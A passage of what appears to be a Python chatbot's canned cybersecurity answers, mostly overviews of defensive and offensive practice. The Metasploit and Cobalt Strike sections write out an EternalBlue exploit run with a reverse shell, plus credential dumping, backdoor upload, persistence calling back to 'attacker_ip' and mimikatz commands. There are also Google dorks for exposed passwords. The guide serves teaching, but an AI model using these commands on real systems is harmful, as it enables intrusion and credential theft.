**📜 Red Team Certifications:**
- OSCP (Offensive Security Certified Professional)
- CEH (Certified Ethical Hacker)
- GPEN (GIAC Penetration Tester)
- CRTO (Certified Red Team Operator)
- OSCE (Offensive Security Certified Expert)

**🎯 Red Team = Find vulnerabilities before attackers do!**"""

        # === BLUE TEAM ===
        if any(phrase in query_lower for phrase in ['blue team', 'blueteam', 'blue-team', 'defensive security', 'soc analyst', 'security operations']):
            return """🔵 **BLUE TEAM - Defensive Security**

**What is Blue Team?**
Blue Team defends organizations by detecting, preventing, and responding to cyber attacks. They protect systems, networks, and data.

**🛡️ Blue Team Objectives:**
- Monitor and detect threats
- Prevent security breaches
- Respond to incidents quickly
- Harden systems and reduce attack surface
- Maintain security posture

---

**📚 BLUE TEAM SKILLS & TOPICS:**

**1. Security Monitoring & SIEM** 📊
   - Log collection and analysis
   - SIEM platforms (Splunk, ELK, QRadar, Microsoft Sentinel)
   - Alert triage and investigation
   - Correlation rules and dashboards
   - Real-time threat detection

**2. Incident Response (IR)** 🚨
   - **IR Phases:**
     1. Preparation
     2. Identification
     3. Containment
     4. Eradication
     5. Recovery
     6. Lessons Learned
   - Incident handling procedures
   - Evidence preservation
   - Communication protocols
   - Post-incident reporting

**3. Threat Hunting** 🔍
   - Proactive threat detection
   - Hypothesis-driven hunting
   - IOC (Indicators of Compromise) analysis
   - Behavioral analysis
   - MITRE ATT&CK framework mapping

**4. System Hardening** 🔒
   - OS hardening (Windows, Linux)
   - Application security configuration
   - Network device hardening
   - CIS Benchmarks implementation
   - Patch management
   - Least privilege principle

**5. Network Security** 🌐
   - Firewall configuration & rules
   - IDS/IPS (Intrusion Detection/Prevention)
   - Network segmentation
   - VPN security
   - Zero Trust Architecture

**6. Digital Forensics** 🔬
   - Disk forensics
   - Memory analysis
   - Network forensics
   - Malware analysis
   - Timeline reconstruction
   - Chain of custody

**7. Endpoint Security** 💻
   - EDR (Endpoint Detection & Response)
   - Antivirus/Anti-malware
   - Application whitelisting
   - Host-based firewalls
   - DLP (Data Loss Prevention)

---

**🛠️ BLUE TEAM TOOLS:**

| Tool | Purpose |
|------|---------|
| **Splunk** | SIEM, log analysis |
| **ELK Stack** | Open-source SIEM |
| **Microsoft Sentinel** | Cloud SIEM |
| **Wireshark** | Network packet analysis |
| **Volatility** | Memory forensics |
| **Autopsy** | Disk forensics |
| **YARA** | Malware detection rules |
| **Snort/Suricata** | IDS/IPS |
| **CrowdStrike/Carbon Black** | EDR solutions |
| **TheHive** | Incident response platform |
| **MISP** | Threat intelligence sharing |
| **osquery** | Endpoint visibility |
| **Zeek (Bro)** | Network security monitoring |
| **Sysmon** | Windows system monitoring |

---

**📜 Blue Team Certifications:**
- CompTIA Security+
- CompTIA CySA+ (Cybersecurity Analyst)
- GCIH (GIAC Certified Incident Handler)
- GCFA (GIAC Certified Forensic Analyst)
- BTL1 (Blue Team Level 1)
- ECIH (EC-Council Certified Incident Handler)

**🛡️ Blue Team = Detect, Defend, and Respond!**"""

        # === PURPLE TEAM ===
        if any(phrase in query_lower for phrase in ['purple team', 'purpleteam', 'purple-team']):
            return """🟣 **PURPLE TEAM - Collaborative Security**

**What is Purple Team?**
Purple Team combines Red Team (offensive) and Blue Team (defensive) efforts to maximize security effectiveness through collaboration.

**🎯 Purple Team Objectives:**
- Bridge gap between offense and defense
- Improve detection and response capabilities
- Share knowledge between teams
- Optimize security investments
- Measure and improve security posture

---

**📚 PURPLE TEAM SKILLS & TOPICS:**

**1. Red-Blue Collaboration** 🤝
   - Joint attack simulations
   - Real-time feedback during exercises
   - Knowledge transfer sessions
   - Shared threat intelligence
   - Attack playbook development

**2. Testing Defenses** 🧪
   - Validate detection rules
   - Test alert effectiveness
   - Identify detection gaps
   - Measure response time
   - Tune security controls

**3. MITRE ATT&CK Framework** 📋
   - Technique mapping
   - Coverage assessment
   - Gap analysis
   - Adversary emulation
   - Detection engineering

**4. Improving SOC Processes** 📈
   - Playbook development
   - Runbook optimization
   - Alert tuning (reduce false positives)
   - Automation opportunities
   - Tool effectiveness review

**5. Security Simulations & Drills** 🎮
   - Tabletop exercises
   - Phishing campaigns (with Blue Team awareness)
   - Red Team vs Blue Team exercises
   - Breach and Attack Simulations (BAS)
   - Adversary emulation plans

**6. Metrics & Reporting** 📊
   - Detection rate measurement
   - Mean Time to Detect (MTTD)
   - Mean Time to Respond (MTTR)
   - Attack success/failure rates
   - Security control effectiveness
   - ROI on security investments

---

**🔄 PURPLE TEAM WORKFLOW:**

```
┌─────────────┐    Simulate    ┌─────────────┐
│  RED TEAM   │ ────────────►  │  ATTACK     │
│  (Attack)   │                │  EXECUTED   │
└─────────────┘                └──────┬──────┘
                                      │
                                      ▼
                               ┌─────────────┐
                               │  DETECTION  │
                               │  TEST       │
                               └──────┬──────┘
                                      │
        ┌─────────────────────────────┴─────────────────────────────┐
        │                                                           │
        ▼                                                           ▼
┌───────────────┐                                         ┌───────────────┐
│ DETECTED? YES │                                         │ DETECTED? NO  │
│ Blue Team Win │                                         │ Improve Rules │
└───────────────┘                                         └───────────────┘
        │                                                           │
        └─────────────────────────┬─────────────────────────────────┘
                                  │
                                  ▼
                          ┌─────────────┐
                          │  FEEDBACK   │
                          │  & IMPROVE  │
                          └─────────────┘
```

---

**🛠️ PURPLE TEAM TOOLS:**

| Tool | Purpose |
|------|---------|
| **Atomic Red Team** | Attack technique testing |
| **MITRE Caldera** | Adversary emulation |
| **AttackIQ** | Breach simulation |
| **SafeBreach** | Continuous validation |
| **Vectr** | Purple team tracking |
| **PlexTrac** | Reporting platform |

---

**📜 Purple Team Certifications:**
- GPEN + GCIH combination
- OSCP + BTL1 combination
- Practical experience in both domains

**🟣 Purple Team = Red + Blue = Better Security!**"""

        # === PENETRATION TESTING DETAILED ===
        if any(phrase in query_lower for phrase in ['pentest', 'penetration test', 'pen test', 'pentesting', 'ethical hacking methodology']):
            return """🔓 **Penetration Testing - Complete Guide**

**What is Penetration Testing?**
Authorized simulated attack on systems to identify security vulnerabilities before malicious hackers exploit them.

---

**📋 PENETRATION TESTING PHASES:**

**Phase 1: Planning & Reconnaissance** 📝
- Define scope and objectives
- Get written authorization
- Gather information:
  - **Passive:** OSINT, Google dorking, Shodan
  - **Active:** Port scanning, service enumeration

**Phase 2: Scanning** 🔍
- Network mapping (Nmap)
- Vulnerability scanning (Nessus, OpenVAS)
- Web app scanning (Burp Suite, OWASP ZAP)
- Service version detection

**Phase 3: Gaining Access (Exploitation)** 💥
- Exploit identified vulnerabilities
- Use Metasploit, manual exploits
- SQL injection, XSS, RCE
- Password attacks (brute force, credential stuffing)

**Phase 4: Maintaining Access** 🔑
- Establish persistence
- Create backdoors
- Escalate privileges
- Move laterally in network

**Phase 5: Post-Exploitation & Analysis** 📊
- Data exfiltration (simulated)
- Document all findings
- Assess business impact
- Clean up (remove tools, backdoors)

**Phase 6: Reporting** 📄
- Executive summary
- Technical findings
- Risk ratings (CVSS)
- Remediation recommendations
- Proof of concepts

---

**🎯 TYPES OF PENETRATION TESTING:**

| Type | Knowledge Level | Description |
|------|----------------|-------------|
| **Black Box** | No knowledge | External attacker view |
| **White Box** | Full knowledge | Complete access to code/docs |
| **Gray Box** | Partial knowledge | Limited internal info |

---

**🌐 TESTING CATEGORIES:**

1. **Network Pentest** - Internal/external infrastructure
2. **Web Application Pentest** - OWASP Top 10 vulnerabilities
3. **Mobile App Pentest** - iOS/Android security
4. **Wireless Pentest** - Wi-Fi security assessment
5. **Social Engineering** - Human vulnerability testing
6. **Physical Pentest** - Building access security
7. **Cloud Pentest** - AWS/Azure/GCP security
8. **API Pentest** - REST/GraphQL security

---

**🛠️ ESSENTIAL PENTEST TOOLS:**

**Reconnaissance:**
- Nmap, Masscan, Shodan, theHarvester, Maltego

**Web Testing:**
- Burp Suite, OWASP ZAP, Nikto, Dirb/Gobuster

**Exploitation:**
- Metasploit, SQLmap, BeEF, Commix

**Password Attacks:**
- John the Ripper, Hashcat, Hydra, Medusa

**Post-Exploitation:**
- Mimikatz, BloodHound, PowerShell Empire

**Reporting:**
- Dradis, PlexTrac, Serpico

---

**📜 Pentest Certifications:**
- OSCP (Most respected)
- CEH (Entry level)
- GPEN (SANS)
- eJPT (Entry level)
- PNPT (Practical)

**🔓 Pentest = Find & Fix Before Hackers Do!**"""

        # === OSINT ===
        if any(phrase in query_lower for phrase in ['osint', 'open source intelligence', 'reconnaissance', 'recon', 'information gathering']):
            return """🔍 **OSINT - Open Source Intelligence**

**What is OSINT?**
Gathering information from publicly available sources to build intelligence about targets.

---

**📚 OSINT CATEGORIES:**

**1. Domain & IP Intelligence** 🌐
- WHOIS lookups
- DNS records (A, MX, TXT, CNAME)
- Subdomain enumeration
- IP geolocation
- ASN information
- Reverse DNS lookups

**Tools:** WHOIS, DNSdumpster, Sublist3r, Amass

**2. Social Media OSINT** 📱
- Profile investigation
- Social connections mapping
- Location data from posts
- Historical posts analysis
- Username correlation across platforms

**Tools:** Maltego, Sherlock, Social Searcher

**3. Email OSINT** 📧
- Email validation
- Associated accounts
- Data breach checks
- Email header analysis
- Corporate email patterns

**Tools:** Hunter.io, Have I Been Pwned, theHarvester

**4. Website OSINT** 🕸️
- Technology stack detection
- Historical versions (Wayback Machine)
- Hidden files/directories
- Certificate transparency logs
- JavaScript analysis

**Tools:** Wappalyzer, BuiltWith, Wayback Machine, Shodan

**5. Document & Metadata OSINT** 📄
- PDF/Office document metadata
- EXIF data from images
- GPS coordinates in photos
- Author information
- Software versions used

**Tools:** ExifTool, FOCA, Metagoofil

**6. Network OSINT** 🔌
- Port scanning (external)
- Service detection
- Banner grabbing
- Internet-facing assets
- IoT device discovery

**Tools:** Nmap, Shodan, Censys, ZoomEye

---

**🛠️ OSINT TOOLS COLLECTION:**

| Category | Tools |
|----------|-------|
| **All-in-One** | Maltego, SpiderFoot, Recon-ng |
| **Domain** | Sublist3r, Amass, crt.sh |
| **People** | Pipl, Spokeo, BeenVerified |
| **Social Media** | Sherlock, Social Analyzer |
| **Email** | Hunter.io, EmailRep |
| **Search Engines** | Google Dorks, Shodan, Censys |
| **Dark Web** | Tor, Ahmia, DarkSearch |

---

**🔎 GOOGLE DORKING EXAMPLES:**

```
site:target.com filetype:pdf
intitle:"index of" password
inurl:admin login
site:target.com ext:sql | ext:db | ext:log
"confidential" filetype:doc site:target.com
```

---

**⚠️ OSINT Ethics:**
- Only collect publicly available information
- Respect privacy laws (GDPR, etc.)
- Don't access private accounts
- Document sources properly
- Use for authorized purposes only

**🔍 OSINT = Knowledge is Power!**"""

        # === INCIDENT RESPONSE ===
        if any(phrase in query_lower for phrase in ['incident response', 'ir process', 'security incident', 'breach response', 'incident handling']):
            return """🚨 **Incident Response - Complete Guide**

**What is Incident Response?**
Organized approach to detecting, containing, and recovering from security incidents.

---

**📋 INCIDENT RESPONSE PHASES (NIST):**

**Phase 1: Preparation** 📝
- Develop IR plan and procedures
- Build IR team (CSIRT/CERT)
- Deploy detection tools
- Establish communication channels
- Conduct training and drills
- Prepare forensic toolkit

**Phase 2: Detection & Analysis** 🔍
- Monitor security alerts
- Analyze suspicious activities
- Determine if incident is real
- Classify incident severity
- Document initial findings
- Notify stakeholders

**Phase 3: Containment** 🛑
- **Short-term:** Isolate affected systems
- **Long-term:** Apply temporary fixes
- Preserve evidence
- Prevent further spread
- Block malicious IPs/domains
- Disable compromised accounts

**Phase 4: Eradication** 🧹
- Remove malware/threats
- Close security gaps
- Apply patches
- Reset compromised credentials
- Rebuild affected systems
- Verify threat removal

**Phase 5: Recovery** 🔄
- Restore systems from backups
- Return to normal operations
- Monitor for reinfection
- Validate system integrity
- Gradual service restoration
- Continue enhanced monitoring

**Phase 6: Lessons Learned** 📊
- Post-incident review meeting
- Document what happened
- Identify improvements
- Update procedures
- Share findings (if appropriate)
- Implement preventive measures

---

**🎯 INCIDENT CLASSIFICATION:**

| Severity | Description | Response Time |
|----------|-------------|---------------|
| **Critical** | Active breach, data exfil | Immediate |
| **High** | Malware outbreak, ransomware | < 1 hour |
| **Medium** | Phishing success, policy violation | < 4 hours |
| **Low** | Suspicious activity, failed attacks | < 24 hours |

---

**📄 INCIDENT RESPONSE CHECKLIST:**

✅ Initial Detection
- [ ] Alert received and validated
- [ ] Incident ticket created
- [ ] Severity assessed
- [ ] Escalation if needed

✅ Investigation
- [ ] Affected systems identified
- [ ] Timeline established
- [ ] Root cause analysis
- [ ] IOCs collected

✅ Containment
- [ ] Systems isolated
- [ ] Evidence preserved
- [ ] Spread prevented
- [ ] Stakeholders notified

✅ Resolution
- [ ] Threat removed
- [ ] Systems restored
- [ ] Monitoring enhanced
- [ ] Documentation complete

---

**🛠️ IR TOOLS:**

| Purpose | Tools |
|---------|-------|
| **SIEM** | Splunk, ELK, QRadar |
| **EDR** | CrowdStrike, Carbon Black |
| **Forensics** | Autopsy, Volatility, FTK |
| **Ticketing** | TheHive, ServiceNow |
| **Communication** | Slack, Teams, PagerDuty |
| **Documentation** | Confluence, Wiki |

**🚨 IR = Detect Fast, Respond Faster!**"""

        # === THREAT HUNTING ===
        if any(phrase in query_lower for phrase in ['threat hunting', 'threat hunt', 'proactive detection', 'hunt threats']):
            return """🎯 **Threat Hunting - Proactive Security**

**What is Threat Hunting?**
Proactively searching for threats that have evaded existing security solutions. Don't wait for alerts - go find the threats!

---

**🔍 THREAT HUNTING APPROACHES:**

**1. Hypothesis-Driven Hunting** 🧠
- Start with a theory based on threat intelligence
- Example: "APT group X uses PowerShell for C2"
- Search for evidence supporting/refuting hypothesis

**2. IOC-Based Hunting** 🎯
- Search for known Indicators of Compromise
- IP addresses, domains, file hashes
- Use threat intelligence feeds

**3. Behavioral Hunting** 📊
- Look for anomalous behavior patterns
- Unusual login times/locations
- Abnormal data transfers
- Suspicious process execution

---

**📋 THREAT HUNTING PROCESS:**

```
┌──────────────────┐
│   HYPOTHESIS     │ ──► What are we looking for?
└────────┬─────────┘
         │
         ▼
┌──────────────────┐
│   INVESTIGATE    │ ──► Query logs, analyze data
└────────┬─────────┘
         │
         ▼
┌──────────────────┐
│   DISCOVER       │ ──► Find evidence of threats
└────────┬─────────┘
         │
         ▼
┌──────────────────┐
│   RESPOND        │ ──► Contain and remediate
└────────┬─────────┘
         │
         ▼
┌──────────────────┐
│   IMPROVE        │ ──► Create detection rules
└──────────────────┘
```

---

**🎯 WHAT TO HUNT FOR:**

**Persistence:**
- Scheduled tasks
- Registry run keys
- Services
- Startup folders

**Lateral Movement:**
- RDP connections
- PsExec usage
- WMI execution
- Pass-the-hash/ticket

**Data Exfiltration:**
- Large outbound transfers
- Cloud storage uploads
- DNS tunneling
- Encrypted traffic to unknown IPs

**Command & Control:**
- Beaconing patterns
- Known C2 frameworks
- Unusual DNS queries
- Long connections

---

**🛠️ HUNTING TOOLS:**

| Tool | Purpose |
|------|---------|
| **Splunk** | Log analysis, queries |
| **ELK Stack** | Open-source log analysis |
| **YARA** | Malware pattern matching |
| **Sigma** | Generic detection rules |
| **osquery** | Endpoint querying |
| **Velociraptor** | Endpoint visibility |
| **Zeek** | Network traffic analysis |

---

**📊 MITRE ATT&CK for Hunting:**

Use ATT&CK framework to:
- Map adversary techniques
- Identify detection gaps
- Build hunting hypotheses
- Prioritize hunting efforts

**🎯 Hunt = Find Threats Before They Find You!**"""

        # === SIEM ===
        if any(phrase in query_lower for phrase in ['siem', 'security information', 'splunk', 'log analysis', 'elk stack', 'qradar']):
            return """📊 **SIEM - Security Information & Event Management**

**What is SIEM?**
Centralized platform for collecting, analyzing, and correlating security events from across your infrastructure.

---

**🎯 SIEM CAPABILITIES:**

**1. Log Collection & Aggregation** 📥
- Collect logs from all sources
- Normalize different log formats
- Central storage and retention
- Real-time ingestion

**2. Event Correlation** 🔗
- Connect related events
- Detect attack patterns
- Reduce noise (false positives)
- Build attack timelines

**3. Alerting & Notification** 🔔
- Real-time threat alerts
- Severity-based prioritization
- Multiple notification channels
- Escalation procedures

**4. Dashboards & Visualization** 📈
- Security metrics overview
- Threat landscape view
- Compliance reporting
- Custom dashboards

**5. Incident Investigation** 🔍
- Search and query capabilities
- Pivot between events
- Timeline analysis
- Evidence collection

---

**🛠️ POPULAR SIEM SOLUTIONS:**

| SIEM | Type | Best For |
|------|------|----------|
| **Splunk** | Commercial | Enterprise, flexibility |
| **Microsoft Sentinel** | Cloud | Azure environments |
| **IBM QRadar** | Commercial | Large enterprises |
| **ELK Stack** | Open-source | Cost-effective, customizable |
| **Wazuh** | Open-source | Compliance, endpoint |
| **LogRhythm** | Commercial | Mid-size organizations |
| **Sumo Logic** | Cloud | Cloud-native |

---

**📥 LOG SOURCES TO COLLECT:**

**Endpoints:**
- Windows Event Logs (Security, System, Application)
- Sysmon (enhanced Windows logging)
- Antivirus/EDR logs
- Application logs

**Network:**
- Firewall logs
- IDS/IPS alerts
- Proxy logs
- DNS logs
- NetFlow data

**Cloud:**
- AWS CloudTrail
- Azure Activity Logs
- GCP Audit Logs
- O365/Google Workspace

**Applications:**
- Web server logs (Apache, Nginx, IIS)
- Database audit logs
- Authentication logs
- Custom application logs

---

**📝 SIEM USE CASES:**

1. **Failed Login Detection**
   - Multiple failed logins → alert
   - Brute force detection

2. **Privilege Escalation**
   - User added to admin group
   - Sudo/runas abuse

3. **Data Exfiltration**
   - Large file downloads
   - Unusual outbound traffic

4. **Malware Detection**
   - Known IOCs in logs
   - Suspicious process execution

5. **Policy Violations**
   - Off-hours access
   - Unauthorized software

---

**💡 SIEM Best Practices:**
- Define clear use cases
- Tune alerts (reduce false positives)
- Document procedures
- Regular reviews and updates
- Train SOC analysts

**📊 SIEM = Your Security Nerve Center!**"""

        # === SOCIAL ENGINEERING DETAILED ===
        if any(phrase in query_lower for phrase in ['social engineering', 'human hacking', 'pretexting', 'baiting', 'tailgating']):
            return """🎭 **Social Engineering - Human Vulnerability Exploitation**

**What is Social Engineering?**
Psychological manipulation of people to perform actions or reveal confidential information. Targets the weakest link: humans.

---

**🎯 SOCIAL ENGINEERING TECHNIQUES:**

**1. Phishing** 🎣
- Fraudulent emails mimicking trusted entities
- Goal: Steal credentials, install malware
- Variants: Spear phishing, Whaling, Smishing, Vishing

**2. Pretexting** 🎭
- Creating fake scenarios to gain trust
- Impersonating IT support, vendors, executives
- Example: "I'm from IT, I need your password to fix an issue"

**3. Baiting** 🪤
- Offering something enticing
- USB drives with malware left in parking lots
- "Free software" downloads

**4. Tailgating (Piggybacking)** 🚪
- Following authorized person through secured doors
- Pretending to be delivery person, new employee
- Physical security bypass

**5. Quid Pro Quo** 🔄
- Offering service in exchange for info
- Fake tech support calls
- "I'll fix your computer if you give me access"

**6. Watering Hole** 💧
- Compromising websites targets visit
- Inject malware on trusted sites
- Industry-specific targeting

**7. Vishing (Voice Phishing)** 📞
- Phone calls from "banks", "IRS", "Microsoft"
- Caller ID spoofing
- Pressure tactics and urgency

**8. Smishing (SMS Phishing)** 📱
- Malicious text messages
- Fake delivery notifications
- Banking alerts with malicious links

---

**🔍 RECOGNIZING SOCIAL ENGINEERING:**

**Red Flags:**
- Urgency or pressure tactics
- Requests for sensitive information
- Too good to be true offers
- Unfamiliar sender/caller
- Unusual requests from "authority"
- Threats or fear tactics
- Grammatical errors/poor formatting

---

**🛡️ DEFENSES:**

**For Individuals:**
- Verify requests through official channels
- Never share passwords/sensitive info
- Be suspicious of unsolicited contacts
- Check URLs before clicking
- Use MFA on all accounts

**For Organizations:**
- Security awareness training
- Simulated phishing campaigns
- Clear reporting procedures
- Verify identity before granting access
- Physical security controls

**🎭 Trust but Verify - Always!**"""

        # === METASPLOIT ===
        if any(phrase in query_lower for phrase in ['metasploit', 'msfconsole', 'meterpreter', 'msf']):
            return """🔧 **Metasploit Framework - Exploitation Toolkit**

**What is Metasploit?**
World's most popular penetration testing framework. Used by security professionals to find vulnerabilities and test defenses.

---

**📦 METASPLOIT COMPONENTS:**

**1. msfconsole** - Main command-line interface
**2. Exploits** - Code to exploit vulnerabilities
**3. Payloads** - Code executed after exploitation
**4. Encoders** - Evade detection
**5. Auxiliary** - Scanning, fuzzing, enumeration
**6. Post** - Post-exploitation modules

---

**🚀 BASIC METASPLOIT WORKFLOW:**

```bash
# Start Metasploit
msfconsole

# Search for exploits
search type:exploit name:smb

# Use an exploit
use exploit/windows/smb/ms17_010_eternalblue

# Show options
show options

# Set target
set RHOSTS 192.168.1.100

# Set payload
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50

# Execute
exploit
```

---

**🎯 COMMON PAYLOADS:**

| Payload | Description |
|---------|-------------|
| `windows/meterpreter/reverse_tcp` | Windows shell, connects back |
| `linux/x64/meterpreter/reverse_tcp` | Linux shell |
| `windows/shell/reverse_tcp` | Basic Windows shell |
| `cmd/unix/reverse_bash` | Unix bash shell |

---

**🐚 METERPRETER COMMANDS:**

```bash
# System info
sysinfo
getuid

# File operations
download C:\\\\secrets.txt
upload /tmp/backdoor.exe

# Process manipulation
ps
migrate 1234

# Credential dumping
hashdump
load kiwi
creds_all

# Network
portfwd add -l 3389 -p 3389 -r target

# Persistence
run persistence -U -i 5 -p 4444 -r attacker_ip
```

---

**🛠️ USEFUL AUXILIARY MODULES:**

```bash
# Port scanning
use auxiliary/scanner/portscan/tcp

# SMB enumeration
use auxiliary/scanner/smb/smb_version

# SSH brute force
use auxiliary/scanner/ssh/ssh_login

# Web scanning
use auxiliary/scanner/http/dir_scanner
```

---

**⚠️ LEGAL DISCLAIMER:**
- Only use on systems you own or have written permission
- Unauthorized access is illegal
- Use for ethical hacking and authorized pentesting only

**🔧 Metasploit = Swiss Army Knife of Pentesting!**"""

        # === COBALT STRIKE ===
        if any(phrase in query_lower for phrase in ['cobalt strike', 'beacon', 'c2 framework', 'adversary simulation']):
            return """⚔️ **Cobalt Strike - Adversary Simulation**

**What is Cobalt Strike?**
Commercial adversary simulation and red team operations tool. Used to simulate advanced persistent threats (APTs).

---

**🎯 KEY FEATURES:**

**1. Beacon Payload** 🔦
- Cobalt Strike's flagship payload
- Stealthy command & control
- Memory-only execution
- Malleable C2 profiles

**2. Team Server** 🖥️
- Central control server
- Multi-user collaboration
- Data sharing between operators

**3. Malleable C2** 🎭
- Customize network indicators
- Mimic legitimate traffic
- Evade detection

**4. Post-Exploitation** 🔓
- Credential harvesting
- Lateral movement
- Privilege escalation
- Data exfiltration

---

**📋 COBALT STRIKE WORKFLOW:**

```
1. Infrastructure Setup
   └─► Team Server deployment
   └─► Listener configuration
   └─► C2 profile customization

2. Initial Access
   └─► Phishing payloads
   └─► Staged/stageless beacons
   └─► Web drive-by

3. Post-Exploitation
   └─► Beacon commands
   └─► Privilege escalation
   └─► Credential dumping
   └─► Lateral movement

4. Persistence
   └─► Registry keys
   └─► Scheduled tasks
   └─► Service installation
```

---

**🔧 BEACON COMMANDS:**

```
# Basic recon
whoami
shell hostname
net view

# Process operations
ps
inject [pid] [arch] [listener]

# Credential theft
hashdump
mimikatz sekurlsa::logonpasswords

# Lateral movement
psexec [target] [listener]
wmi [target] [listener]

# File operations
upload [local] [remote]
download [remote]
```

---

**🛡️ DETECTING COBALT STRIKE:**

**Network Indicators:**
- Default C2 profiles (if not customized)
- Beacon check-in patterns
- Unusual HTTPS traffic

**Host Indicators:**
- Named pipes (default patterns)
- Memory-only payloads
- Process injection

**Tools for Detection:**
- Sigma rules
- YARA rules
- EDR solutions
- Network monitoring

**⚔️ Know the Attack to Build the Defense!**"""

        # === DIGITAL FORENSICS ===
        if any(phrase in query_lower for phrase in ['forensics', 'digital forensics', 'forensic analysis', 'evidence collection', 'autopsy', 'volatility']):
            return """🔬 **Digital Forensics - Investigation & Analysis**

**What is Digital Forensics?**
Scientific examination of digital evidence to investigate cybercrimes, security incidents, and policy violations.

---

**📋 FORENSICS PROCESS:**

**1. Identification** 🔍
- Identify potential evidence sources
- Computers, phones, servers, cloud
- Document initial observations

**2. Preservation** 🔒
- Create forensic images (bit-by-bit copy)
- Maintain chain of custody
- Use write blockers
- Hash verification (MD5, SHA256)

**3. Collection** 📦
- Acquire evidence properly
- Document everything
- Maintain evidence integrity
- Follow legal procedures

**4. Examination** 🔬
- Analyze forensic images
- Extract relevant data
- Recover deleted files
- Timeline analysis

**5. Analysis** 📊
- Correlate findings
- Build timeline of events
- Identify indicators of compromise
- Determine root cause

**6. Reporting** 📝
- Document findings
- Technical and executive summaries
- Legal admissible format
- Present conclusions

---

**🖥️ FORENSICS TYPES:**

**1. Disk Forensics** 💾
- Hard drive/SSD analysis
- File recovery
- Partition analysis
- Timeline reconstruction

**Tools:** Autopsy, FTK, EnCase, Sleuth Kit

**2. Memory Forensics** 🧠
- RAM analysis
- Running processes
- Network connections
- Malware detection

**Tools:** Volatility, Rekall, WinDBG

**3. Network Forensics** 🌐
- Packet capture analysis
- Traffic reconstruction
- Connection analysis
- Data exfiltration detection

**Tools:** Wireshark, NetworkMiner, Zeek

**4. Mobile Forensics** 📱
- Smartphone analysis
- App data extraction
- Call/SMS history
- Location data

**Tools:** Cellebrite, Oxygen Forensic

---

**🛠️ ESSENTIAL FORENSICS TOOLS:**

| Tool | Purpose |
|------|---------|
| **Autopsy** | Disk forensics (open-source) |
| **FTK** | Commercial forensic toolkit |
| **EnCase** | Enterprise forensics |
| **Volatility** | Memory analysis |
| **Wireshark** | Network packet analysis |
| **KAPE** | Fast artifact collection |
| **Eric Zimmerman Tools** | Windows artifacts |
| **Velociraptor** | Endpoint collection |

---

**📝 WINDOWS ARTIFACTS:**

- Registry hives (SAM, SYSTEM, SOFTWARE)
- Event logs (Security, System, Application)
- Prefetch files
- MFT (Master File Table)
- $UsnJrnl (change journal)
- Browser history/cache
- Recycle Bin

**🔬 Forensics = Find the Truth in the Data!**"""

        # === SYSTEM HARDENING ===
        if any(phrase in query_lower for phrase in ['hardening', 'system hardening', 'os hardening', 'secure configuration', 'cis benchmark']):
            return """🔒 **System Hardening - Reducing Attack Surface**

**What is System Hardening?**
Process of securing systems by reducing vulnerabilities and attack surface through secure configurations.

---

**📋 HARDENING CATEGORIES:**

**1. Operating System Hardening** 💻

**Windows:**
- Disable unnecessary services
- Remove unused features
- Configure Windows Firewall
- Enable audit logging
- Apply security baselines (CIS, STIG)
- Disable SMBv1
- Enable LSA protection
- Configure AppLocker/WDAC

**Linux:**
- Remove unnecessary packages
- Configure iptables/firewalld
- Set secure file permissions
- Disable root login via SSH
- Configure SELinux/AppArmor
- Enable audit logging
- Restrict cron access
- Secure GRUB bootloader

**2. Network Hardening** 🌐
- Segment networks
- Implement VLANs
- Configure firewalls (default-deny)
- Disable unused ports/protocols
- Enable 802.1X
- Use encrypted protocols (SSH, HTTPS)
- Configure IDS/IPS

**3. Application Hardening** 📱
- Remove default credentials
- Disable debug modes
- Apply least privilege
- Enable secure headers
- Configure input validation
- Keep software updated

---

**📜 CIS BENCHMARKS:**

Industry-standard security configurations for:
- Windows 10/11/Server
- Linux (Ubuntu, RHEL, CentOS)
- macOS
- Network devices (Cisco, Palo Alto)
- Cloud (AWS, Azure, GCP)
- Applications (Apache, MySQL)

---

**🔧 HARDENING CHECKLIST:**

**User Management:**
- [ ] Strong password policies
- [ ] Account lockout policies
- [ ] Remove default accounts
- [ ] Implement MFA
- [ ] Least privilege principle

**Services:**
- [ ] Disable unnecessary services
- [ ] Remove unused software
- [ ] Configure service accounts
- [ ] Restrict service permissions

**Network:**
- [ ] Enable host-based firewall
- [ ] Disable unused protocols
- [ ] Configure secure DNS
- [ ] Block unnecessary ports

**Logging:**
- [ ] Enable security logging
- [ ] Configure audit policies
- [ ] Forward logs to SIEM
- [ ] Regular log review

**Updates:**
- [ ] Enable automatic updates
- [ ] Regular patch management
- [ ] Vulnerability scanning
- [ ] Third-party patching

---

**🛠️ HARDENING TOOLS:**

| Tool | Purpose |
|------|---------|
| **CIS-CAT** | CIS Benchmark assessment |
| **Lynis** | Linux/Unix auditing |
| **OpenSCAP** | Security compliance |
| **Windows Security Baseline** | Microsoft baseline |
| **Nessus** | Vulnerability scanning |
| **Ansible/Chef/Puppet** | Automated hardening |

**🔒 Harden = Reduce Attack Surface!**"""

        # === MITRE ATT&CK ===
        if any(phrase in query_lower for phrase in ['mitre', 'att&ck', 'attack framework', 'mitre attack', 'tactics techniques']):
            return """📋 **MITRE ATT&CK Framework**

**What is MITRE ATT&CK?**
Knowledge base of adversary tactics and techniques based on real-world observations. Essential for threat intelligence, detection, and red teaming.

---

**🎯 ATT&CK STRUCTURE:**

**Tactics (WHY)** - Adversary goals
**Techniques (HOW)** - Methods to achieve goals
**Sub-techniques** - Specific implementations
**Procedures** - Real-world examples

---

**📊 ENTERPRISE ATT&CK TACTICS:**

| ID | Tactic | Description |
|----|--------|-------------|
| TA0001 | **Initial Access** | Getting into the network |
| TA0002 | **Execution** | Running malicious code |
| TA0003 | **Persistence** | Maintaining foothold |
| TA0004 | **Privilege Escalation** | Gaining higher permissions |
| TA0005 | **Defense Evasion** | Avoiding detection |
| TA0006 | **Credential Access** | Stealing credentials |
| TA0007 | **Discovery** | Understanding environment |
| TA0008 | **Lateral Movement** | Moving through network |
| TA0009 | **Collection** | Gathering target data |
| TA0010 | **Exfiltration** | Stealing data out |
| TA0011 | **Command & Control** | Communicating with implants |
| TA0040 | **Impact** | Disruption/destruction |

---

**🔍 COMMON TECHNIQUES:**

**Initial Access:**
- T1566: Phishing
- T1190: Exploit Public-Facing Application
- T1078: Valid Accounts

**Execution:**
- T1059: Command and Scripting Interpreter
- T1204: User Execution
- T1053: Scheduled Task/Job

**Persistence:**
- T1547: Boot or Logon Autostart
- T1136: Create Account
- T1543: Create or Modify System Process

**Defense Evasion:**
- T1027: Obfuscated Files
- T1070: Indicator Removal
- T1055: Process Injection

**Credential Access:**
- T1003: OS Credential Dumping
- T1110: Brute Force
